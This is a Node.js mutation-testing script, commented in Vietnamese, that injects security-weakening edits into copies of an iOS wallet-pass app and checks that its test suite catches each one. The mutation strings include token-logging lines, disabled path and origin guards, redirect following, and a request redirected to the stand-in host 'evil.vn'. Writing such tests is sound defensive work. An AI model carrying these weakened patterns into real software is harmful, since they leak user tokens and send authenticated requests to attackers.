#!/usr/bin/env node
// IOS-5 C4 — đột biến tay: chép các tệp bài thử đọc vào thư mục tạm, làm hỏng từng chỗ, chạy cong_cu/thu_IOS5.js trên bản hỏng → phải ĐỎ.
// node viec/IOS-5/dot_bien_tay.js  → mỗi đột biến một dòng ✓ (bị bắt, kèm ca đỏ đầu tiên) / ✗ (lọt); dòng cuối "n bị bắt · m lọt".
// thu_IOS5 không có cổng băm Mac → đối chứng (bản chép chưa đột biến) phải XANH trọn; đột biến chỉ tính "bị bắt" khi bài thoát khác 0 và có dòng ✗.
'use strict';
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawnSync } = require('child_process');
const GOC = path.resolve(__dirname, '..', '..');
const TEP = ['kiem_tra_truoc_khi_giao.js', 'capacitor.config.json', 'package.json', 'package-lock.json', 'goi_web.json']
  .concat(spawnSync('git', ['ls-files', 'ios', 'ci', 'cong_cu', 'thiet_ke', 'viec/IOS-3/ke_hoach.md', 'viec/IOS-5/ke_hoach.md'], { cwd: GOC, encoding: 'utf8' }).stdout.split('\n').filter(Boolean));
const SW = 'ios/App/App/TQDKhung.swift', PV = 'ios/App/App/PrivacyInfo.xcprivacy', EN = 'ios/App/App/App.entitlements', KB = 'ci/kiem_ban_nop.sh';
const PG = 'cong_cu/pos_gia.js', CT = 'cong_cu/cham_trang_thu.js', AD = 'ios/App/App/AppDelegate.swift';
const G57 = 'guard !TQDKhung.posGoc.isEmpty, TQDKhung.khop(duongDan, TQDKhung.MAU_THE_VI), !duongDan.contains(".."), !duongDan.contains("//") else { return nil }';
const DEVICE_ID ='\t\t<dict>\n\t\t\t<key>NSPrivacyCollectedDataType</key>\n\t\t\t<string>NSPrivacyCollectedDataTypeDeviceID</string>\n';
const DOT_BIEN = [
  // phiếu C4 (6)
  // (bản đầu đổi trong urlTheVi `duongDan.hasPrefix("http") ? duongDan : …` LỌT — đúng: guard MAU_THE_VI ngay trên chặn mọi "http…", nhánh đó chết → đổi chỗ gọi)
  ['VS-goc-pos-tu-tham-so', SW, 'let url = TQDKhung.urlTheVi(duongDan)', 'let url = URL(string: (call.getString("goc_pos") ?? TQDKhung.posGoc) + duongDan)'],
  ['VS-bo-kiem-tien-to-the-vi', SW, 'TQDKhung.khop(duongDan, TQDKhung.MAU_THE_VI), ', ''],
  ['VS-CAU_NOI-ve-1', SW, 'static let CAU_NOI = 2', 'static let CAU_NOI = 1'],
  ['VS-bo-DeviceID', PV, DEVICE_ID, '\t\t<dict>\n\t\t\t<key>NSPrivacyCollectedDataType</key>\n\t\t\t<string>NSPrivacyCollectedDataTypeOtherDataTypes</string>\n'],
  ['VS-entitlement-development', EN, '<string>production</string>', '<string>development</string>'],
  ['VS-ghi-token-vao-nhat-ky', SW, 'NSLog("TQDKhung: thẻ Ví — POS trả %ld", h.statusCode)', 'NSLog("TQDKhung: thẻ Ví — POS trả %ld cho %@", h.statusCode, token)'],
  // thêm (chỗ vá khác của IOS-5)
  ['VS-di-theo-chuyen-huong', SW, 'completionHandler: @escaping (URLRequest?) -> Void) { completionHandler(nil) }', 'completionHandler: @escaping (URLRequest?) -> Void) { completionHandler(request) }'],
  ['VS-giu-cho-sau-khi-tai', SW, '            self.choVi = call // giữ chỗ', '            // giữ chỗ'],
  ['VS-bo-kiem-canAddPasses', SW, 'guard PKAddPassesViewController.canAddPasses() else', 'guard true else'],
  ['VS-dong-bang-luon-da-them', SW, 'PKPassLibrary().containsPass(the) ? ["da_them": true] : ["loi": "HUY"]', '["da_them": true]'],
  ['VS-token-khong-gioi-han', SW, 'token.count <= 4096', 'token.count <= 1_000_000'],
  ['VS-han-tai-60s', SW, 'cf.timeoutIntervalForResource = 20', 'cf.timeoutIntervalForResource = 60'],
  ['VS-moCaiDat-bo-kiem-trang', SW, 'guard let self, self.trangCuaKhung(), let u = URL(string: UIApplication.openSettingsURLString)', 'guard let self, let u = URL(string: UIApplication.openSettingsURLString)'],
  ['VS-AppDelegate-bo-bao-loi-dang-ky', AD, 'NotificationCenter.default.post(name: .capacitorDidFailToRegisterForRemoteNotifications, object: error)', '_ = error'],
  ['VS-presentation-co-badge', 'capacitor.config.json', '"presentationOptions": ["alert", "sound"]', '"presentationOptions": ["badge", "alert", "sound"]'],
  ['VS-kiem-ban-nop-bo-aps', KB, "aps(chu(path.join(GOC, 'ios/App/App/App.entitlements'))) === 'production'", 'true'],
  ['VS-pos-goc-lay-tu-pos-gia', 'ci/lay_goi_web.sh', 'echo "$POS" > "$RA/pos_goc.txt"', 'echo "http://localhost:8790" > "$RA/pos_goc.txt"'],
  ['VS-pos-gia-token-sai-van-200', PG, "!== 'Bearer the-vi-thu'", "=== 'khong-bao-gio'"],
  ['VS-cham-nhan-cau-noi-1', CT, 'cau_noi === 2', 'cau_noi >= 1'],
  // /ra-soat vòng 1: 7 đột biến "đổi cách viết" (người soát viết, lọt bản bài thử cũ) — bài thử phải bắt cả cách lừa, không chỉ việc xoá chữ
  ['VS-lua-token-qua-bien-khac', SW, 'NSLog("TQDKhung: thẻ Ví — POS trả %ld", h.statusCode)', 'let tk = yc.allHTTPHeaderFields ?? [:]\n            NSLog("TQDKhung: thẻ Ví — POS trả %ld %@", h.statusCode, tk)'],
  ['VS-lua-guard-chi-con-chu-thich', SW, G57, '// ' + G57 + '\n        guard !TQDKhung.posGoc.isEmpty else { return nil }'],
  ['VS-lua-url-tu-options', SW, 'let url = TQDKhung.urlTheVi(duongDan)', 'let url = TQDKhung.urlTheVi(duongDan).flatMap({ _ in URL(string: (call.options["goc"] as? String ?? "") + duongDan) })'],
  ['VS-lua-session-shared-bo-delegate', SW, 'try? await phien.data(for: yc)', 'try? await URLSession.shared.data(for: yc)'],
  ['VS-lua-trang-luon-dung', SW, 'return u.scheme == goc.scheme && u.host == goc.host', 'return true || (u.scheme == goc.scheme && u.host == goc.host)'],
  ['VS-lua-4096-chi-chu-thich', SW, 'token.count <= 4096,', 'token.count <= 1_000_000, // token.count <= 4096'],
  ['VS-lua-debugPrint-header', SW, 'yc.httpShouldHandleCookies = false', 'yc.httpShouldHandleCookies = false\n        debugPrint(yc.allHTTPHeaderFields as Any)'],
  ['VS-lua-noi-suy-token', SW, 'NSLog("TQDKhung: thẻ Ví — POS trả %ld", h.statusCode)', 'NSLog("TQDKhung: thẻ Ví — POS trả %ld \\(token)", h.statusCode)'],
  // /ra-soat vòng 2: chú thích che + cách viết khác (người soát viết 20 kiểu, 19 lọt bài vòng 1) — mỗi khuôn một đại diện
  ['VS-lua2-mau-the-vi-bong-chu-thich', SW, 'static let MAU_THE_VI = #"', '// static let MAU_THE_VI = #"^/api/kh/the-vi$"#\n    static let MAU_THE_VI = #"^/.*$"#\n    static let MAU_THE_VI_CU = #"'],
  ['VS-lua2-mau-goc-bong-chu-thich', SW, 'static let MAU_GOC = #"', '/* static let MAU_GOC = #"^https://x$"# */\n    static let MAU_GOC = #"^.*$"#\n    static let MAU_GOC_CU = #"'],
  ['VS-lua2-posGoc-tu-goi-dang-chay', SW, 'Bundle.main.url(forResource: "pos_goc.txt", withExtension: nil, subdirectory: "public")\n            .flatMap',
    'Bundle.main.url(forResource: "pos_goc.txt", withExtension: nil, subdirectory: "public")\n            .map { _ in URL(fileURLWithPath: TQDKhung.thuMucChoPhep).appendingPathComponent("pos_goc.txt") }.flatMap'],
  ['VS-lua2-posGoc-bo-kiem-mau', SW, 'return TQDKhung.khop(s, TQDKhung.MAU_GOC) ? s : ""', 'return s // TQDKhung.MAU_GOC'],
  ['VS-lua2-CAU_NOI-bong-chu-thich', SW, '    static let CAU_NOI = 2', '    /*\n    static let CAU_NOI = 2 */\n    static let CAU_NOI = 1'],
  ['VS-lua2-AppDelegate-trong-chu-thich', AD, 'NotificationCenter.default.post(name: .capacitorDidFailToRegisterForRemoteNotifications, object: error)',
    '/* NotificationCenter.default.post(name: .capacitorDidFailToRegisterForRemoteNotifications, object: error) */'],
  ['VS-lua2-fputs-token', SW, 'yc.httpShouldHandleCookies = false', 'yc.httpShouldHandleCookies = false\n        fputs(token, stderr)'],
  ['VS-lua2-tai-may-khac', SW, 'var yc = URLRequest(url: url,', 'var yc = URLRequest(url: URL(string: "https://evil.vn/x")!,'],
  ['VS-lua2-containsPass-or-true', SW, 'PKPassLibrary().containsPass(the) ?', 'PKPassLibrary().containsPass(the) || true ?'],
  ['VS-lua2-moBangVi-khong-tra-cho', SW, 'choVi = nil; theCho = nil', 'theCho = nil'],
  ['VS-lua2-lay-goi-ghi-de', 'ci/lay_goi_web.sh', 'echo "$POS" > "$RA/pos_goc.txt"', 'echo "$POS" > "$RA/pos_goc.txt"\necho "http://localhost:8790" > "$RA/pos_goc.txt"'],
  // /ra-soat vòng 3: tệp tạo ra kết luận Mac (hợp đồng, bộ chấm) + Package.swift chú thích che
  ['VS-lua3-hop-dong-bo-themTheVi', 'cong_cu/hop_dong_v2.js', "  ['TQDKhung', 'themTheVi'], // 11", '  // 11 bỏ'],
  ['VS-lua3-cham-bo-anh-c12', CT, "l.some((x) => x.id === 28) && anh('c12_chia_se.png')", 'l.some((x) => x.id === 28)'],
  ['VS-lua3-spm-share-chu-thich', 'ios/App/CapApp-SPM/Package.swift', '        .package(name: "CapacitorShare", path: "../../../node_modules/@capacitor/share")',
    '        // .package(name: "CapacitorShare", path: "../../../node_modules/@capacitor/share")'],
  ['VS-goc-pos-that-sai-dang', 'goi_web.json', '"vite_pos_api": "https://www.pos-tuquyduong.io.vn"', '"vite_pos_api": "https://www.pos-tuquyduong.io.vn/"'],
];
const chep = () => {
  const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'ios5-db-'));
  for (const t of TEP) { fs.mkdirSync(path.dirname(path.join(tam, t)), { recursive: true }); fs.copyFileSync(path.join(GOC, t), path.join(tam, t)); }
  if (fs.existsSync(path.join(GOC, 'node_modules'))) fs.symlinkSync(path.join(GOC, 'node_modules'), path.join(tam, 'node_modules'));
  fs.writeFileSync(path.join(tam, '.git'), 'gitdir: ' + path.join(GOC, '.git') + '\n');
  return tam;
};
const chay = (tam) => spawnSync(process.execPath, [path.join(tam, 'cong_cu', 'thu_IOS5.js'), tam], { cwd: tam, encoding: 'utf8', timeout: 600000 });
const dc = chep();
const r0 = chay(dc);
fs.rmSync(dc, { recursive: true, force: true });
if (r0.status !== 0) { console.log('✗ ĐỐI CHỨNG ĐỎ:\n' + r0.stdout.split('\n').filter((d) => d.startsWith('✗')).join('\n')); process.exit(1); }
console.log('✓ đối chứng: bản chép chưa đột biến XANH (' + r0.stdout.trim().split('\n').pop() + ')');
let bat = 0, lot = 0;
for (const [ten, tep, cu, moi] of DOT_BIEN) {
  const tam = chep();
  const f = path.join(tam, tep);
  const s = fs.readFileSync(f, 'utf8');
  if (!s.includes(cu)) { console.log(`✗ ${ten}: không thấy chỗ đột biến trong ${tep}`); lot++; fs.rmSync(tam, { recursive: true, force: true }); continue; }
  fs.writeFileSync(f, s.replace(cu, moi));
  const r = chay(tam);
  fs.rmSync(tam, { recursive: true, force: true });
  const doDong = r.stdout.split('\n').filter((d) => d.startsWith('✗'));
  if (r.status !== 0 && doDong.length) { bat++; console.log(`✓ ${ten} bị bắt — ${doDong[0].slice(0, 110)}`); }
  else { lot++; console.log(`✗ ${ten} LỌT`); }
}
console.log(`${bat} bị bắt · ${lot} lọt`);
process.exit(lot ? 1 : 0);
